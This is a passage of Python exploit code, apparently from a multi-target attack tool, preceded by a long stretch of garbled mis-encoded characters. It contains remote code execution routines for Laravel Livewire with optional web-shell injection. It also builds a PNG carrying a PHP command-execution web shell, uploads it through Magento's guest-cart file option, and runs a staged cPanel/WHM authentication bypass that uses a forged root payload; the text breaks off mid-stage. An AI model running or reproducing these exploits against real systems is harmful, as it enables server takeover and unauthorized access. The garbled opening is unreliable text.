ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã¢â‚¬Â¦Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬ÃƒÂ¢Ã¢â‚¬Å¾Ã‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€šÃ‚Â ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¾Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¾ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬ÃƒÂ¢Ã¢â‚¬Å¾Ã‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â¦ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã¢â‚¬Â¦Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬ÃƒÂ¢Ã¢â‚¬Å¾Ã‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€šÃ‚Â ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¾Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã¢â‚¬Â¦Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬ÃƒÂ¢Ã¢â‚¬Å¾Ã‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â¦ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¦ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬ÃƒÂ¢Ã¢â‚¬Å¾Ã‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â¦ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã¢â‚¬Â¦Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬ÃƒÂ¢Ã¢â‚¬Å¾Ã‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€šÃ‚Â ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¾Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã¢â‚¬Â¦Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€šÃ‚Â¦ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬ÃƒÂ¢Ã¢â‚¬Å¾Ã‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â¦ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã¢â‚¬Â ÃƒÂ¢Ã¢â€šÂ¬Ã¢â€žÂ¢ÃƒÆ’Ã†â€™Ãƒâ€šÃ‚Â¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡Ãƒâ€šÃ‚Â¬ÃƒÆ’Ã¢â‚¬Â¦Ãƒâ€šÃ‚Â¡ÃƒÆ’Ã†â€™Ãƒâ€ Ã¢â‚¬â„¢ÃƒÆ’Ã‚Â¢ÃƒÂ¢Ã¢â‚¬Å¡Ã‚Â¬Ãƒâ€¦Ã‚Â¡ÃƒÆ’Ã†â€™ÃƒÂ¢Ã¢â€šÂ¬Ã…Â¡ÃƒÆ’Ã¢â‚¬Å¡Ãƒâ€šÃ‚Â APP_KEY might be incorrect.')
                return False
            self.logger.info('Payload works!')
            self.exploit_success = True
            self.print_output(res.text)
            return True

    def send_inject_payload(self):
        snapshot_content = json.loads(html.unescape(self._working_snapshot_raw))
        snapshot_content.pop('checksum')
        self.payload = {'_token': self.token, 'components': [{'snapshot': self._working_snapshot_raw, 'updates': {}, 'calls': []}]}
        self.build_payload(snapshot_content)
        url = f'{self.base_url}{self.update_uri}'
        if self.update_uri.startswith(('http://', 'https://')):
            url = self.update_uri
        self.session.post(url, json=self.payload, timeout=10)

    def run(self):
        if not self._ready:
            return self.get_result()
        try:
            self.page_content = self.session.get(self.url, timeout=5)
        except Exception as e:
            self.logger.error(f'Connection error GET -> {self.url}: {e}')
            return self.get_result()
        if not self.check_livewire():
            self.logger.error('Target does not seem to be running Livewire.')
            return self.get_result()
        self.check_livewire_version()
        if not self.check_snapshot():
            self.logger.error('No snapshots found.')
            return self.get_result()
        try:
            self.exploit()
            if self.exploit_success and self.inject:
                self.inject_webshell()
        except Exception as e:
            self.logger.error(f'Request failed: {e}')
        self.print_summary('APP_KEY')
        return self.get_result()

class LivewireExploitWithoutAppKey(_LivewireExploit):

    def __init__(self, url, debug, function, param, headers, proxy_url, check, force=False, inject=False, webshell_path=None):
        self.force = force
        super().__init__(url, debug, function, param, headers, proxy_url, check=check, force=force, inject=inject, webshell_path=webshell_path)

    def stage1(self, param_name, snapshot):
        payload = {'_token': self.token, 'components': [{'snapshot': snapshot, 'updates': {param_name: []}, 'calls': []}]}
        url = f'{self.base_url}{self.update_uri}'
        if self.update_uri.startswith(('http://', 'https://')):
            url = self.update_uri
        res = self.session.post(url, json=payload, timeout=10)
        return res.json()

    def _build_stage2_payload(self, snapshot, param):
        json_payload = _lw_fresh_payload()
        json_payload['_token'] = self.token
        json_payload['components'][0]['snapshot'] = snapshot
        updated_payload = json_payload['components'][0]['updates']
        updated_payload[param] = updated_payload.pop('TARGET')
        user_payload = json_payload['components'][0]['updates'][param][1][0]['a'][0]['close'][0][0][0]['chained'][0]
        user_payload = user_payload.replace('[FUNCTION_LEN]', str(len(self.function)))
        user_payload = user_payload.replace('[FUNCTION]', self.function)
        user_payload = user_payload.replace('[PARAM_LEN]', str(len(self.param)))
        user_payload = user_payload.replace('[PARAM]', self.param)
        json_payload['components'][0]['updates'][param][1][0]['a'][0]['close'][0][0][0]['chained'][0] = user_payload
        return json_payload

    def stage2(self, snapshot, param):
        json_payload = self._build_stage2_payload(snapshot, param)
        self.logger.info(f"Sending payload {self.function}('{self.param}').")
        url = f'{self.base_url}{self.update_uri}'
        if self.update_uri.startswith(('http://', 'https://')):
            url = self.update_uri
        res = self.session.post(url, json=json_payload, timeout=10)
        if res.status_code != 200 or '"snapshot"' in res.text:
            self.logger.error('Server error or exploit failed.')
            return False
        self.logger.info('Payload works!')
        self.exploit_success = True
        self._working_snapshot = snapshot
        self._working_param = param
        self.print_output(res.text)
        return True

    def send_inject_payload(self):
        try:
            snapshot_content = json.loads(self._working_snapshot)
            fresh_snapshot = self.stage1(self._working_param, json.dumps(snapshot_content))['components'][0]['snapshot']
        except Exception as e:
            self.logger.error(f'Injection failed (stage1 error): {e}')
            return
        json_payload = self._build_stage2_payload(fresh_snapshot, self._working_param)
        url = f'{self.base_url}{self.update_uri}'
        if self.update_uri.startswith(('http://', 'https://')):
            url = self.update_uri
        self.session.post(url, json=json_payload, timeout=10)

    def exploit(self):
        self.logger.info('Running exploit without APP_KEY.')
        stop = False
        self.token = self.get_csrf_token(self.page_content.text)
        if self.token is None:
            self.logger.error('Cannot locate CSRF token. Exiting.')
            return
        self.update_uri = self.get_update_uri(self.page_content.text)
        if self.update_uri is None:
            self.logger.error('Cannot locate update URI. Exiting.')
            return
        all_snapshots = re.findall('wire:snapshot="([^"]*)"', self.page_content.text)
        self.logger.info(f'Found {len(all_snapshots)} snapshot(s).')
        for i, snapshot in enumerate(all_snapshots, 1):
            if stop:
                break
            if len(all_snapshots) > 1:
                self.logger.info(f'Trying snapshot {i}/{len(all_snapshots)}...')
            snapshot_content = json.loads(html.unescape(snapshot))
            if len(snapshot_content['data']) == 0:
                self.logger.error('No param found.')
                continue
            self.logger.info(f"Found {len(snapshot_content['data'].keys())} param(s).")
            potential_rce_param = self.check_array_param(snapshot_content['data'])
            if potential_rce_param is not None:
                self.logger.info(f'{potential_rce_param} is object type, triggering RCE.')
                if self.stage2(json.dumps(snapshot_content), potential_rce_param):
                    break
            else:
                self.logger.warning('No object-type param found, attempting bruteforce.')
            for param in snapshot_content['data'].keys():
                self.logger.info(f'Trying param {param}.')
                try:
                    new_snapshot = self.stage1(param, json.dumps(snapshot_content))['components'][0]['snapshot']
                except Exception:
                    self.logger.error('Casting as array failed.')
                    continue
                if self.stage2(new_snapshot, param):
                    stop = True
                    break

    def run(self):
        if not self._ready:
            return self.get_result()
        try:
            self.page_content = self.session.get(self.url, timeout=5)
        except Exception as e:
            self.logger.error(f'Connection error GET -> {self.url}: {e}')
            return self.get_result()
        if not self.check_livewire():
            self.logger.error('Target does not seem to be running Livewire.')
            return self.get_result()
        if not self.check_livewire_version():
            self.logger.warning('Target does not appear to be vulnerable.')
            if not self.force:
                return self.get_result()
            self.logger.warning('Running exploit anyway (--force).')
        if self.only_check:
            return self.get_result()
        if not self.check_snapshot():
            self.logger.error('No snapshots found.')
            return self.get_result()
        try:
            self.exploit()
            if self.exploit_success and self.inject:
                self.inject_webshell()
        except Exception as e:
            self.logger.error(f'Request failed: {e}')
        self.print_summary('Without APP_KEY')
        return self.get_result()


_SHELL_PASSWORD = 'c'
_MAGENTO_JSON_HEADERS = {'Accept': 'application/json', 'Content-Type': 'application/json'}

def _magento_create_png(payload: str) -> bytes:
    sig = b'\x89PNG\r\n\x1a\n'
    ihdr_data = struct.pack('>IIBBBBB', 1, 1, 8, 2, 0, 0, 0)
    ihdr_chunk = struct.pack('>I', len(ihdr_data)) + b'IHDR' + ihdr_data
    ihdr_chunk += struct.pack('>I', zlib.crc32(ihdr_chunk[4:]) & 4294967295)
    raw_data = b'\x00\x00\x00\x00'
    compressed = zlib.compress(raw_data)
    idat_chunk = struct.pack('>I', len(compressed)) + b'IDAT' + compressed
    idat_chunk += struct.pack('>I', zlib.crc32(idat_chunk[4:]) & 4294967295)
    comment_text = f'Comment\x00{payload}'.encode('latin-1')
    text_chunk = struct.pack('>I', len(comment_text)) + b'tEXt' + comment_text
    text_chunk += struct.pack('>I', zlib.crc32(text_chunk[4:]) & 4294967295)
    iend_chunk = struct.pack('>I', 0) + b'IEND'
    iend_chunk += struct.pack('>I', zlib.crc32(iend_chunk[4:]) & 4294967295)
    return sig + ihdr_chunk + idat_chunk + text_chunk + iend_chunk

def _magento_test_upload_shell(base_url: str, timeout: int=30):
    try:
        shell_payload = f"""<?php\nif(isset($_REQUEST['{_SHELL_PASSWORD}'])){{\n    $cmd = $_REQUEST['{_SHELL_PASSWORD}'];\n    echo "<pre>";\n    system($cmd);\n    echo "</pre>";\n}} else {{\n    echo "Web Shell Active. Use ?{_SHELL_PASSWORD}=command";\n}}\n?>"""
        shell_filename = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8)) + '.php'
        try:
            malicious_png = _magento_create_png(shell_payload)
            b64_payload = base64.b64encode(malicious_png).decode()
        except Exception:
            b64_payload = base64.b64encode(shell_payload.encode()).decode()
        session = requests.Session()
        session.verify = False
        resp = session.post(base_url + '/graphql', headers=_MAGENTO_JSON_HEADERS, json={'query': '{ products(search: "", pageSize: 1) { items { sku } } }'}, timeout=timeout)
        if resp.status_code != 200:
            return (False, None)
        data = resp.json()
        if 'data' not in data or 'products' not in data['data'] or (not data['data']['products']['items']):
            return (False, None)
        sku = data['data']['products']['items'][0]['sku']
        resp = session.post(base_url + '/rest/default/V1/guest-carts', headers=_MAGENTO_JSON_HEADERS, timeout=timeout)
        if resp.status_code != 200:
            return (False, None)
        cart_id = resp.json()
        json_body = {'cart_item': {'product_option': {'extension_attributes': {'custom_options': [{'extension_attributes': {'file_info': {'base64_encoded_data': b64_payload, 'name': shell_filename, 'type': 'image/png'}}, 'option_id': '12345', 'option_value': 'file'}]}}, 'qty': 1, 'sku': sku}}
        session.post(f'{base_url}/rest/default/V1/guest-carts/{cart_id}/items', headers=_MAGENTO_JSON_HEADERS, json=json_body, timeout=timeout)
        time.sleep(2)
        paths_to_check = [f'/pub/media/custom_options/quote/{shell_filename[0]}/{shell_filename[1]}/{shell_filename}', f'/media/custom_options/quote/{shell_filename[0]}/{shell_filename[1]}/{shell_filename}', f'/pub/media/custom_options/quote/{shell_filename[0]}/{shell_filename}', f'/media/custom_options/quote/{shell_filename[0]}/{shell_filename}', f'/pub/media/custom_options/quote/{shell_filename}', f'/media/custom_options/quote/{shell_filename}', f'/pub/media/import/{shell_filename}', f'/media/import/{shell_filename}', f'/pub/media/tmp/catalog/product/{shell_filename}', f'/media/tmp/catalog/product/{shell_filename}', f'/pub/media/custom_options/quote/{cart_id}/{shell_filename}', f'/media/custom_options/quote/{cart_id}/{shell_filename}']
        for path in paths_to_check:
            try:
                full_url = base_url + path
                resp = session.get(full_url, timeout=timeout)
                if resp.status_code == 200:
                    test_url = f'{full_url}?{_SHELL_PASSWORD}=echo ShellActive'
                    resp = session.get(test_url, timeout=timeout)
                    if resp.status_code == 200 and 'ShellActive' in resp.text:
                        return (True, full_url)
            except Exception:
                continue
        return (False, None)
    except requests.exceptions.Timeout:
        return (False, None)
    except Exception:
        return (False, None)

_CPANEL_PAYLOAD_B64 = 'cm9vdDp4DQpzdWNjZXNzZnVsX2ludGVybmFsX2F1dGhfd2l0aF90aW1lc3RhbXA9OTk5OTk5OTk5OQ0KdXNlcj1yb290DQp0ZmFfdmVyaWZpZWQ9MQ0KaGFzcm9vdD0x'
_RE_CANONICAL = re.compile('^https?://([^:/]+)')
_RE_CPSESS = re.compile('/cpsess\d{10}')
_SERVICE_PORT = {'WHM': '2087', 'cPanel': '2083'}
_SERVICE_PORT_HTTP = {'WHM': '2086', 'cPanel': '2082'}
_COOKIE_NAME = {'WHM': 'whostmgrsession', 'cPanel': 'cpsession'}
_LICENSE_KEYWORDS = ('cannot read license', 'license file', 'license invalid', 'license expired', 'license required', 'no license')

def _cpanel_new_session():
    s = requests.Session()
    s.verify = False
    return s

@dataclass
class _CpanelTarget:
    scheme: str
    host: str
    port: str
    original: str
    service: str = 'WHM'

def _cpanel_parse_target(raw: str, service: str='WHM') -> _CpanelTarget:
    raw = raw.strip()
    if not raw:
        raise ValueError('empty url')
    if '://' not in raw:
        raw = 'https://' + raw
    p = urllib.parse.urlparse(raw)
    if p.port:
        port = str(p.port)
        service = 'cPanel' if port == '2083' else 'WHM'
    else:
        port = _SERVICE_PORT[service]
    return _CpanelTarget(scheme=p.scheme, host=p.hostname, port=port, original=raw, service=service)

def _cpanel_parse_targets(raw: str) -> list:
    raw = raw.strip()
    if not raw:
        raise ValueError('empty url')
    if '://' not in raw:
        raw = 'https://' + raw
    p = urllib.parse.urlparse(raw)
    if p.port:
        return [_cpanel_parse_target(raw)]
    return [_cpanel_parse_target(raw, 'WHM'), _cpanel_parse_target(raw, 'cPanel')]

def _cpanel_normalize_key(t: _CpanelTarget) -> str:
    return f'{t.host}:{t.port}:{t.service}'

def _cpanel_discover_canonical(session, t: _CpanelTarget) -> str:
    url = f'{t.scheme}://{t.host}:{t.port}/openid_connect/cpanelid'
    try:
        resp = session.get(url, headers={'Connection': 'close'}, allow_redirects=False, verify=False, timeout=15)
        loc = resp.headers.get('Location', '')
        m = _RE_CANONICAL.search(loc)
        if m:
            return m.group(1)
    except Exception:
        pass
    return t.host

def _cpanel_do_request(session, method: str, t: _CpanelTarget, canonical: str, path: str, headers: dict=None, data=None):
    url = f'{t.scheme}://{t.host}:{t.port}{path}'
    h = {'Host': f'{canonical}:{t.port}', 'Connection': 'close'}
    if headers:
        h.update(headers)
    return session.request(method, url, headers=h, data=data, allow_redirects=False, verify=False, timeout=15)

def _cpanel_stage1(session, t: _CpanelTarget, canonical: str) -> str:
    cookie_key = _COOKIE_NAME[t.service]
    data = urllib.parse.urlencode({'user': 'root', 'pass': 'wrong'})
    resp = _cpanel_do_request(session, 'POST', t, canonical, '/login/?login_only=1', headers={'Content-Type': 'application/x-www-form-urlencoded'}, data=data)
    for cookie_str in resp.raw.headers.getlist('Set-Cookie'):
        if cookie_str.startswith(f'{cookie_key}='):
            val = cookie_str.split('=', 1)[1].split(';', 1)[0]
            decoded = urllib.parse.unquote(val)
            idx = decoded.find(',')
            if idx >= 0:
                return decoded[:idx]
            return decoded
    raise ValueError(f'no {cookie_key} cookie returned')

def _cpanel_stage2(session, t: _CpanelTarget, canonical: str, cookie_enc: str) -> str:
    cookie_key = _COOKIE_NAME[t.service]
    resp = _cpanel_do_request(session, 'GET', t, canonical, '/', headers={'Authorization': f'Basic {_CPANEL_PAYLOAD_B64}', 'Cookie': f'{cookie_key}={cookie_enc}'})
    loc = resp.headers.get('Location', '')
    m = _RE_CPSESS.search(loc)
    if not m:
        raise ValueError(f'no cpsess token leaked (HTTP {resp.status_code}), likely patched')
    return m.group(0)

def _cpanel_stage3(session, t: _CpanelTarget, canonical: str, cookie_enc: str) -> None:
    cookie_key = _COOKIE_NAME[t.service]
    if t.service == 'WHM':
        path = '/scripts2/listaccts'
        check_texts = ['Token denied', 'WHM Login']
    else:
        path = '/frontend/paper_lantern/index.html'
        check_texts = ['cPanel', 'Login', 'Unauthorized']
    resp = _cpanel_do_request(session, 'GET', t, canonical, path, headers={'Cookie': f'{cookie_key}={cookie_enc}'})
    body = resp.text[:4096]
    if t.service == 'WHM':
        if resp.status_code != 401 or not any((c in body for c in check_texts)):
